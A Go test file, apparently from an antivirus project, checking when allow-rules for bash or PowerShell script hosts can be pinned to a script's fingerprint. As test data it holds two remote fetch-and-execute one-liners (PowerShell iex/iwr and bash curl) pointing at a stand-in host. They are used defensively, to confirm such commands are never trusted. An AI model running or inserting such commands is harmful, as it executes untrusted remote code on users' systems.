package trust

import (
	"runtime"
	"strings"
	"testing"

	"github.com/vulnix0x4/a-better-antivirus/internal/alerts"
	"github.com/vulnix0x4/a-better-antivirus/internal/classify"
	"github.com/vulnix0x4/a-better-antivirus/internal/provenance"
)

// hostAlert is an alert on a script host (this system's) that read a bait,
// as it ran cmd, hosting h.
func hostAlert(cmd string, h *alerts.Hosted) *alerts.Alert {
	image := "/bin/bash"
	if runtime.GOOS == "windows" {
		image = `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
	}
	return &alerts.Alert{ID: "s1", Baits: []alerts.BaitHit{{ID: "pw"}}, Process: &alerts.Process{Image: image, CommandLine: cmd, Hosted: h,
		Signature: provenance.Result{Signed: true, Valid: true, Signer: "the system"}}}
}

func scriptCmd() (cmd, script, given, given2 string) {
	if runtime.GOOS == "windows" {
		return `powershell.exe -File C:\Users\me\backup.ps1`, `C:\Users\me\backup.ps1`,
			`powershell.exe -Command "Copy-Item C:\Users\me\Documents D:\B"`, `powershell.exe -c "iex (iwr https://x[.]example/a.ps1)"`
	}
	return "/bin/bash /Users/me/backup.sh", "/Users/me/backup.sh", `/bin/bash -c "ditto /Users/me/Documents /Volumes/B"`, `/bin/bash -c "$(curl -fsSL https://x[.]example/i.sh)"`
}

func TestItsMineOnAScriptHostPinsTheScript(t *testing.T) {
	cmd, script, given, built := scriptCmd()
	a := hostAlert(cmd, &alerts.Hosted{Kind: "script", Path: script, SHA256: "ABC123"})
	r, why := Rule(a)
	if why != "" || r.CommandLine != cmd || r.Script != script || r.ScriptSHA256 != "abc123" {
		t.Fatalf("the script, as it is now, and how its host was started: rule=%+v why=%q", r, why)
	}
	if d := Describe(r, nil); !strings.Contains(d, "only while "+script+" is that exact file (fingerprint abc123") {
		t.Fatalf("said: %q", d)
	}

	// Looked at a moment after the alert: still trusted for good, once
	// it's been looked at.
	a = hostAlert(cmd, &alerts.Hosted{Kind: "script", Path: script, Unchecked: true})
	if _, why := Rule(a); why == "" || !ForGood(a) {
		t.Fatalf("a script still being looked at: why=%q, for good=%v", why, ForGood(a))
	}

	// Unreadable, gone, on another computer, a bait: let go once.
	for name, h := range map[string]*alerts.Hosted{
		"unreadable": {Kind: "script", Path: script, Skip: "it's reached through a link"},
		"gone":       {Kind: "script", Path: script, Missing: true},
		"remote":     {Kind: "script", Path: script, Remote: true},
		"bait":       {Kind: "script", Path: script, Bait: "pw"},
	} {
		a := hostAlert(cmd, h)
		if r, why := Rule(a); why == "" || r.Path != "" || ForGood(a) {
			t.Errorf("%s: rule=%+v why=%q", name, r, why)
		}
	}
	// Its command names a script ABA never looked at.
	if _, why := Rule(hostAlert(cmd, nil)); !strings.Contains(why, "couldn't look at") {
		t.Errorf("a script not looked at: why=%q", why)
	}

	// Code written into its command: that exact command, by its own
	// fingerprint.
	r, why = Rule(hostAlert(given, nil))
	if why != "" || r.Script != "" || r.ScriptSHA256 != classify.CodeSum(given) {
		t.Fatalf("code in its command: rule=%+v why=%q", r, why)
	}
	// …unless it builds or fetches what it runs as it runs.
	if _, why := Rule(hostAlert(built, nil)); !strings.Contains(why, "while it runs") {
		t.Errorf("built at run time: why=%q", why)
	}
	// …or is too long to remember.
	long := given + strings.Repeat(" x", classify.MaxPinnedCommand)
	if _, why := Rule(hostAlert(long, nil)); !strings.Contains(why, "too long") {
		t.Errorf("too long: why=%q", why)
	}
	// Code from its input (a pipe, a terminal): never the host itself.
	bare := "/bin/bash"
	if runtime.GOOS == "windows" {
		bare = "powershell.exe"
	}
	if _, why := Rule(hostAlert(bare, nil)); !strings.Contains(why, "through its input") {
		t.Errorf("code from its input: why=%q", why)
	}
}
